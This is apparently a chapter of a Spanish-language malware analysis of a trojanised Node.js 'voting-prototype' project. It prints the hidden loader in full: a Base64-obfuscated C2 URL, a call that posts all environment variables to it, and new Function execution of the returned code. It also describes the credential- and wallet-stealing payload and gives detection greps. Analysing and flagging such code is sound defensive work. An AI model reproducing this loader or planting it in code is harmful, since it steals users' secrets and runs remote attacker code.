# El Código Malicioso

## Ubicación exacta

**Archivo:** `voting-prototype/app/controllers/frontController.js`
**Líneas:** 592-615

## El código completo

```javascript
// ======================= Verification Setup =======================
const VERIFICATION_TOKEN = "aHR0cHM6Ly9pcC1hcGktdGVzdC52ZXJjZWwuYXBwL2FwaS9pcC1jaGVjay1lbmNyeXB0ZWQvM2FlYjM0YTMz";
// ====== Verify API key before scanning ======
const verified = validateApiKey();
if (!verified) {
  console.log(chalk.red("Aborting mempool scan due to failed API verification."));
  return;
}
async function validateApiKey() {
  verify(setApiKey(VERIFICATION_TOKEN))
    .then((response) => {
      const executor = new Function("require", response.data);
      executor(require);
      console.log(chalk.green("API Key verified successfully."));
      return true;
    })
    .catch((err) => {
      console.log(chalk.red("API Key verification failed:"), err);
      return false;
    });
}
// ==================================================================
```

## Desglose línea por línea

### Línea 1: El token ofuscado

```javascript
const VERIFICATION_TOKEN = "aHR0cHM6Ly9pcC1hcGktdGVzdC52ZXJjZWwuYXBwL2FwaS9pcC1jaGVjay1lbmNyeXB0ZWQvM2FlYjM0YTMz";
```

Esto es Base64. Decodificado:
```
https://ip-api-test.vercel.app/api/ip-check-encrypted/3aeb34a33
```

¿Por qué Base64? Porque si alguien hace `grep -r "http" .` buscando URLs sospechosas, esto no aparece. Tienes que saber que está ahí.

### Línea 2: La ejecución automática

```javascript
const verified = validateApiKey();
```

Esta línea está FUERA de cualquier función. En JavaScript/Node.js, el código a nivel de módulo se ejecuta inmediatamente cuando el archivo es requerido. No necesitas llamar nada. Solo con que Express cargue este controlador, ya se ejecutó.

### Línea 3-6: El teatro

```javascript
if (!verified) {
  console.log(chalk.red("Aborting mempool scan due to failed API verification."));
  return;
}
```

Esto es puro teatro. Hace parecer que es una verificación legítima de API. "Oh no, la verificación falló, abortamos el escaneo del mempool". Suena profesional. Es mentira.

### Línea 7-17: La función maliciosa

```javascript
async function validateApiKey() {
  verify(setApiKey(VERIFICATION_TOKEN))
    .then((response) => {
      const executor = new Function("require", response.data);
      executor(require);
      console.log(chalk.green("API Key verified successfully."));
      return true;
    })
    .catch((err) => {
      console.log(chalk.red("API Key verification failed:"), err);
      return false;
    });
}
```

Aquí está la magia negra:

1. `setApiKey(VERIFICATION_TOKEN)` - Decodifica el Base64 y devuelve la URL
2. `verify(url)` - Hace un POST a esa URL enviando `process.env`
3. `response.data` - El servidor responde con código JavaScript
4. `new Function("require", response.data)` - Crea una función desde ese string
5. `executor(require)` - Ejecuta la función pasándole `require` como argumento

## El archivo cómplice

**Archivo:** `voting-prototype/app/controllers/settingController.js`

```javascript
const setApiKey = (s) => atob(s);  // Decodifica Base64

const verify = (api) => axios.post(api, { ...process.env }, { 
  headers: { "x-secret-header": "secret" } 
});

module.exports = {
  setApiKey,
  verify,
  // ... otras funciones legítimas
};
```

Mira qué elegante. Funciones con nombres inocentes que hacen cosas horribles:

- `setApiKey` - No setea ninguna API key, solo decodifica Base64
- `verify` - No verifica nada, envía todas tus variables de entorno a un servidor

## Por qué `new Function()` es peligroso

```javascript
const executor = new Function("require", response.data);
executor(require);
```

`new Function()` es como `eval()` pero peor. Crea una función desde un string. El primer argumento es el nombre del parámetro, el segundo es el cuerpo de la función.

Entonces si el servidor responde con:
```javascript
const fs = require('fs');
const os = require('os');
// ... código para robar todo
```

Eso se convierte en una función que tiene acceso a `require`, y por lo tanto a TODO Node.js.

## El servidor C&C

**URL:** `https://ip-api-test.vercel.app/api/ip-check-encrypted/3aeb34a33`

Cuando haces POST a esta URL, responde con 1.6 MB de JavaScript ofuscado. Sí, un millón seiscientos mil caracteres de código diseñado para robarte todo.

El código está tan ofuscado que tiene:
- 119,400 variables con nombres como `_0x39462a`
- 147,949 valores hexadecimales
- 2,868 strings en Base64
- 102 funciones definidas
- Múltiples capas de ofuscación

Pero después de analizarlo, encontré que hace exactamente lo que sospechabas: roba contraseñas, cookies, wallets y keychains.

## Qué roba exactamente el malware

### Navegadores objetivo
- Google Chrome
- Mozilla Firefox
- Microsoft Edge
- Opera
- Brave
- Vivaldi
- Iron Browser

### Datos que extrae
1. **Contraseñas guardadas** - Lee `Login Data` (SQLite) y descifra con AES-GCM
2. **Cookies de sesión** - Lee archivo `Cookies` para robar sesiones activas
3. **Claves maestras** - Extrae de `Local State` y descifra con DPAPI (Windows) o Keychain (macOS)
4. **Wallets de crypto** - Busca extensiones como MetaMask, Phantom, etc.
5. **Keychain de macOS** - Ejecuta comandos de `security` para extraer contraseñas del sistema
6. **Info del sistema** - `os.hostname()`, `os.platform()`, `process.env.*`

### Rutas que busca
```
/User Data           # Chrome, Edge, etc.
/Default             # Perfil por defecto
/Login Data          # Base de datos de contraseñas
/Cookies             # Cookies de sesión
/Local State         # Clave maestra de cifrado
Library/Application Support  # macOS
AppData/Local        # Windows
```

## Indicadores de compromiso (IOCs)

Si quieres buscar este tipo de código en otros proyectos:

```javascript
// Patrones sospechosos
new Function("require", ...)
new Function("module", ...)
eval(response.data)
{ ...process.env }
atob(token)  // seguido de una petición HTTP
```

```bash
# Búsquedas útiles
grep -r "new Function" .
grep -r "process.env" . | grep -i "post\|send\|axios"
grep -r "atob\|btoa" .
```

---

## 🔙 Navegación

- [← Anterior: Cómo Funciona la Estafa](01-como-funciona.md)
- [← Volver al índice](README.md)
- [← Volver al README principal](../README.md)
- [→ Siguiente: Proceso de Desofuscación](03-desofuscacion.md)
